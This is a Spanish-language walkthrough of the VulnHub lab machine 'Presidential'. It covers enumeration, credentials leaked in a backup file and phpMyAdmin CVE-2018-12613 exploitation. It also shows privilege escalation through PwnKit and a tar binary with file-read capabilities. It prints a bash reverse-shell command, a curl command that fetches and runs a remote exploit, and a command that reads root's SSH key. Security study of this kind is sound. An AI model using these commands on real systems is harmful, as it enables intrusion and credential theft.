# Writeup

## Resumen ejecutivo

La máquina expone dos servicios: HTTP (puerto 80, Apache 2.4.6 sobre CentOS con PHP 5.5.38), que aloja una página que simula un sistema de votación electoral, y SSH (puerto 2082, OpenSSH 7.4). El vector de acceso inicial parte de la enumeración de directorios, donde se descubre `config.php` (vacío) y, mediante una búsqueda de extensiones `.bak`, su copia de respaldo `config.php.bak`, que filtra credenciales de una base de datos (`votebox:casoj3FFASPsbyoRP`). Una enumeración posterior de subdominios vía fuzzing de vhosts revela un host adicional que aloja un panel de `phpMyAdmin` en su versión 4.8.1, vulnerable a `CVE-2018-12613`, un fallo de inclusión local de archivos (LFI) autenticado que deriva en ejecución remota de código al envenenar el archivo de sesión de PHP con código malicioso inyectado vía una consulta SQL. Explotando esta vulnerabilidad con el script público de Exploit-DB (ID 50457), adaptado a la ruta de sesiones de CentOS, se obtiene una reverse shell. La escalada de privilegios presenta dos caminos: el primero aprovecha una versión vulnerable de `pkexec` (`CVE-2021-4034`, PwnKit), explotada" con un binario precompilado descargado vía `curl` al no disponer de `gcc`; el segundo, más fiel al diseño original de la máquina, parte de crackear el hash del usuario `admin` hallado en la base de datos de `phpMyAdmin` y, una vez dentro de esa cuenta, abusar de la capability `cap_dac_read_search` asignada al binario `/usr/bin/tarS` para leer la clave privada SSH de root y acceder directamente como ese usuario. La dificultad **Media/Difícil** asignada se justifica por la cadena de enumeración necesaria (fuerza bruta de directorios, descubrimiento de backups, fuzzing de subdominios), la explotación de una CVE que requiere una técnica de envenenamiento de sesión no trivial, y la existencia de dos rutas de escalada que exigen abuso de capabilities o explotación de una vulnerabilidad de kernel/Polkit.

| Creador | Nombre de la máquina | Dificultad | Plataforma |
| --- | --- | --- | --- |
| Thomas Williams | Presidential | Media / Difícil | VulnHub |

## Hosts discovery (descubrimiento de hosts)

![](imagenes/1.png)

## Enumeración

```bash
# Nmap 7.99 scan initiated Wed Apr 29 00:54:29 2026 as: /usr/lib/nmap/nmap -p 80,2082 -sCV -sS -Pn -vvv -oN nmap.txt -oX nmap.xml 192.168.0.112
Nmap scan report for votenow (192.168.0.112)
Host is up, received arp-response (0.00046s latency).
Scanned at 2026-04-29 00:54:29 -04 for 7s

PORT     STATE SERVICE REASON         VERSION
80/tcp   open  http    syn-ack ttl 64 Apache httpd 2.4.6 ((CentOS) PHP/5.5.38)
|_http-title: Ontario Election Services &raquo; Vote Now!
|_http-server-header: Apache/2.4.6 (CentOS) PHP/5.5.38
| http-methods: 
|   Supported Methods: GET HEAD POST OPTIONS TRACE
|_  Potentially risky methods: TRACE
2082/tcp open  ssh     syn-ack ttl 64 OpenSSH 7.4 (protocol 2.0)
| ssh-hostkey: 
|   2048 06:40:f4:e5:8c:ad:1a:e6:86:de:a5:75:d0:a2:ac:80 (RSA)
| ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQDMI84YRpnLBsf4QIK/qH3yifMs49tmZDsZI54D8PxWcmSabJORvZTktzCgH1prKFSr0ZcYLFVGX10vn1v2VFFAXZexf5ApjUaJ0OpWNks3P2BIXMWdugkQ1MdP38lcRBksH6+a84dMeA3qtODwA2CpRkKUlhrLuUjlDiB+YAGDhH6Ku0uiGkYAu9zUSW6OETSmWU7BrixYvWJX0E3jWraevF3lgZCl7i0ou8si0b/iXEuQYX0qO4orcdEp1IAZX0K4j+hH7ssfRvlU9Y8wNDXMFvElbnObmS6Rn3s/y9Zru7RYVWu96dbVN1qWrLvdozuOYENVXwjdDiA2YGzD0Hy9
|   256 e9:e6:3a:83:8e:94:f2:98:dd:3e:70:fb:b9:a3:e3:99 (ECDSA)
| ecdsa-sha2-nistp256 AAAAE2VjZHNhLXNoYTItbmlzdHAyNTYAAAAIbmlzdHAyNTYAAABBBDil7d9FyzMoBaDDMs6JSw8ZJfGi57gkbnU5ghrPBeYx9Lm4zHcP883tOQjnBthnyrjnvCTHfGlppDsdDmHS1eM=
|   256 66:a8:a1:9f:db:d5:ec:4c:0a:9c:4d:53:15:6c:43:6c (ED25519)
|_ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIIujGDZtzykOiJxKJi59sA5VD17ENBvz5UM3FdvghWJv
MAC Address: B4:8C:9D:DB:51:E5 (AzureWave Technology)

Read data files from: /usr/share/nmap
Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
# Nmap done at Wed Apr 29 00:54:36 2026 -- 1 IP address (1 host up) scanned in 7.32 seconds

```

| Vector | Servicio (Puerto) | Servicio    | Qué permite                          | Qué intentar        | Notas |
| ------ | ----------------- | ----------- | ------------------------------------- | -------------------- | ----- |
| 1      | Apache (80)       | httpd 2.4.6 | Gran abanico de vulnerabilidades web  |                      |       |
| 2      | ssh (2082)        | OpenSSH 7.4 | Acceso autenticado a la máquina       | Buscar credenciales |       |

### HTTP

Tenemos una página que simula las elecciones presidenciales

![](imagenes/2.png)

![Posible dominio](imagenes/3.png)

En la primera enumeración de directorios arrojó estos resultados:

```bash
❯ sudo gobuster dir -u votenow.local -w /usr/share/seclists/Discovery/Web-Content/DirBuster-2007_directory-list-2.3-big.txt -x php,html,txt,js -o votenow.local.txt

index.html           (Status: 200) [Size: 11713]
about.html           (Status: 200) [Size: 20194]
assets               (Status: 301) [Size: 236] [--> http://votenow.local/assets/]
config.php           (Status: 200) [Size: 0]
```

Probé con más wordlists pero no arrojaban nada nuevo, así que decidí buscar archivos con extensión `.bak`, fue así como encontré el archivo `config.php.bak`, el cual en el primer escaneo no nos permitía ver

```bash
❯ sudo gobuster dir -u votenow.local -w /usr/share/seclists/Discovery/Web-Content/DirBuster-2007_directory-list-lowercase-2.3-big.txt -x php.bak,html.bak,js.bak -o votenow.bak.txt 

assets               (Status: 301) [Size: 236] [--> http://votenow.local/assets/]
config.php.bak       (Status: 200) [Size: 107]
```

**config.php.bak**

El archivo corresponde a una conexión a una base de datos, por lo que seguramente, de fondo, en alguna parte de la página se esté tramitando una query a la base de datos para cargar cierta información

```php
<?php

$dbUser = "votebox";
$dbPass = "casoj3FFASPsbyoRP";
$dbHost = "localhost";
$dbname = "votebox";

?>
```

Luego de enumerar bastante pude descubrir un subdominio de nombre `safedata`

```
❯ ffuf -w /usr/share/seclists/Discovery/DNS/dns-Jhaddix.txt -u http://votenow.local -H "Host: FUZZ.votenow.local" -fs 11713

        /'___\  /'___\           /'___\       
       /\ \__/ /\ \__/  __  __  /\ \__/       
       \ \ ,__\\ \ ,__\/\ \/\ \ \ \ ,__\      
        \ \ \_/ \ \ \_/\ \ \_\ \ \ \ \_/      
         \ \_\   \ \_\  \ \____/  \ \_\       
          \/_/    \/_/   \/___/    \/_/       

       v2.1.0-dev
________________________________________________

 :: Method           : GET
 :: URL              : http://votenow.local
 :: Wordlist         : FUZZ: /usr/share/seclists/Discovery/DNS/dns-Jhaddix.txt
 :: Header           : Host: FUZZ.votenow.local
 :: Follow redirects : false
 :: Calibration      : false
 :: Timeout          : 10
 :: Threads          : 40
 :: Matcher          : Response status: 200-299,301,302,307,401,403,405,500
 :: Filter           : Response size: 11713
________________________________________________

datasafe                [Status: 200, Size: 9503, Words: 439, Lines: 69, Duration: 192ms]
[WARN] Caught keyboard interrupt (Ctrl-C)

```

**datasafe.votenow.local**

En el dominio tenemos un panel de login de `phpmyadmin`

![](imagenes/4.png)

Aquí podemos probar las credenciales que encontramos antes en el `config.php.bak`, comprobando que podemos acceder

Dentro de `phpmyadmin` lo primero que hago es ver la versión de este, notando que la versión es `4.8.1`

![](imagenes/5.png)

Al buscar en `searchsploit` arrojó varios resultados, pero el más interesante es el que dice `RCE`

```
phpMyAdmin 4.8.1 - (Authenticated) Local File Inclusion (1) | php/webapps/44924.txt
phpMyAdmin 4.8.1 - (Authenticated) Local File Inclusion (2) | php/webapps/44928.txt
phpMyAdmin 4.8.1 - Remote Code Execution (RCE) | php/webapps/50457.py
```

## Explotación

Esta vulnerabilidad de RCE identificada como `CVE-2018-12613`, afecta a las versiones `4.8.0 y 4.8.1` de phpMyAdmin. Se trata de un fallo de inclusión de archivos locales (LFI) que puede derivar en la ejecución remota de código (RCE) si el atacante logra autenticarse en la aplicación.

El problema reside en la forma en que phpMyAdmin valida el parámetro `target` en el archivo `index.php`. La aplicación intenta verificar este parámetro contra una lista blanca de páginas permitidas, pero debido a un error en la lógica de filtrado, es posible engañar al sistema utilizando una doble codificación URL o manipulando la cadena de consulta.

### Mecanismo de explotación

El proceso para lograr la ejecución de código sigue estos pasos:

1. **Autenticación:** El atacante debe iniciar sesión con éxito en phpMyAdmin.
2. **Inyección del payload:** El atacante ejecuta una consulta SQL que contiene código PHP malicioso, por ejemplo: `SELECT '<?php system("id"); ?>';`. Este código se almacena temporalmente en el archivo de sesión del servidor web (normalmente en un directorio como `/var/lib/php/sessions/`).
3. **Inclusión del archivo de sesión:** El atacante aprovecha la vulnerabilidad LFI para incluir su propio archivo de sesión. Para ello, utiliza una URL construida con saltos de directorio (`../`) y un truco de codificación para saltar la validación del parámetro `target`.
4. **Ejecución:** Al incluir el archivo de sesión a través de la función vulnerable de PHP, el servidor interpreta y ejecuta el código PHP que se inyectó previamente en la consulta SQL.

### Ataque para conseguir un RCE

Para obtener la ejecución remota de código (RCE) en el servidor objetivo, utilizaremos el exploit referenciado en **Exploit-DB** con el ID **[50457](https://www.exploit-db.com/exploits/50457)**. Este script automatiza el aprovechamiento de la vulnerabilidad de inclusión de archivos locales (LFI) identificada como **CVE-2018-12613**.

> - ***Exploit Title:** phpMyAdmin 4.8.1 - Remote Code Execution (RCE)*
> - ***Exploit Author:** samguy*
> - ***Vulnerability Discovery By:** ChaMd5 & Henry Huang*

### Cambios - Corrección de la ruta de sesiones (LFI Path)

Este fue el cambio más importante para que el exploit funcionara en la máquina **Presidential**. El script original apuntaba a una ruta genérica de Debian/Ubuntu, pero al tratarse de un sistema basado en **CentOS**, la ruta es distinta.

- **Original:** `/var/lib/php/sessions/sess_{}`
- **Modificado:** `/var/lib/php/session/sess_{}`

![Ejecución exitosa](imagenes/6.png)

Al momento de ejecutarlo aparecían unos errores que no afectaban a la ejecución pero se veía mal, así que se añadió el `2>/dev/null` para ocultar el `stderr`

## Post Explotación

Para entablar la reverse shell se ejecutó el script de la siguiente forma

```bash
❯ python exploit.py datasafe.votenow.local 80 / votebox casoj3FFASPsbyoRP "bash -c 'bash -i >& /dev/tcp/192.168.0.131/4444 0>&1'" 2>/dev/nul
```

![](imagenes/7.png)

## Escalada de privilegios

### Primera forma

Al buscar por binarios con permisos SUID encontré `pkexec`; este tenía la versión `1.112`, por lo que era vulnerable al `CVE-2021-4034`. Lamentablemente, la máquina no contaba con `gcc` para compilar los scripts programados en `.c`, pero sí tenía `curl`.

Esto me permitió usar el siguiente [repositorio de GitHub](https://github.com/ly4k/PwnKit), el cual contiene el binario ya compilado y permite descargarlo y ejecutarlo con el siguiente comando:

```bash
sh -c "$(curl -fsSL https://raw.githubusercontent.com/ly4k/PwnKit/main/PwnKit.sh)"
```

![](imagenes/8.png)

El creador seguramente no tenía contemplada esta vulnerabilidad, ya que publicó la máquina en 2020, previo a la salida del PwnKit

### Segunda forma

La segunda forma es la ruta original con la que se creó esta máquina. Al momento de entrar a `phpmyadmin` podemos ver que hay una tabla username con un usuario `admin` y el siguiente hash `$2y$12$d/nOEjKNgk/epF2BeAFaMu8hW4ae3JJk8ITyh48q97awT/G7eQ11i`

Al momento de hacer un `cat /etc/passwd` podemos ver que hay un usuario `admin`, si crackeamos la contraseña obtendremos la credencial `Stella` con la que podremos acceder al usuario

En el directorio de admin tendremos la siguiente pista:

```
Reminders:
1) Utilise new commands to backup and compress sensitive files
```

Una de las cosas que hay que enumerar siempre en una escalada de privilegios son las capabilities; al momento de hacerlo podemos ver lo siguiente

```bash
[admin@votenow ~]$ getcap -r / 2>/dev/null 
/usr/bin/newgidmap = cap_setgid+ep
/usr/bin/newuidmap = cap_setuid+ep
/usr/bin/ping = cap_net_admin,cap_net_raw+p
/usr/bin/tarS = cap_dac_read_search+ep
/usr/sbin/arping = cap_net_raw+p
/usr/sbin/clockdiff = cap_net_raw+p
/usr/sbin/suexec = cap_setgid,cap_setuid+ep
```

Un binario interesante es `/usr/bin/tarS` ya que contiene la capability `cap_dac_read_search+ep`; esta es extremadamente potente porque permite a un proceso saltarse por completo las comprobaciones de los permisos de lectura de archivos y las comprobaciones de lectura/ejecución de directorios. En esencia, te otorga la capacidad de leer cualquier archivo del sistema

Para explotar eso haremos lo siguiente:

```
/usr/bin/tarS -cvf ssh_key.tar /root/.ssh/id_rsa
```

Esto lo que hace es comprimir la clave privada de SSH del usuario root, lo que nos permite traerla a nuestra máquina y acceder por SSH a root

![Clave obtenida](imagenes/9.png)

Ya con la clave privada podemos acceder por SSH directamente desde la máquina víctima

![](imagenes/10.png)
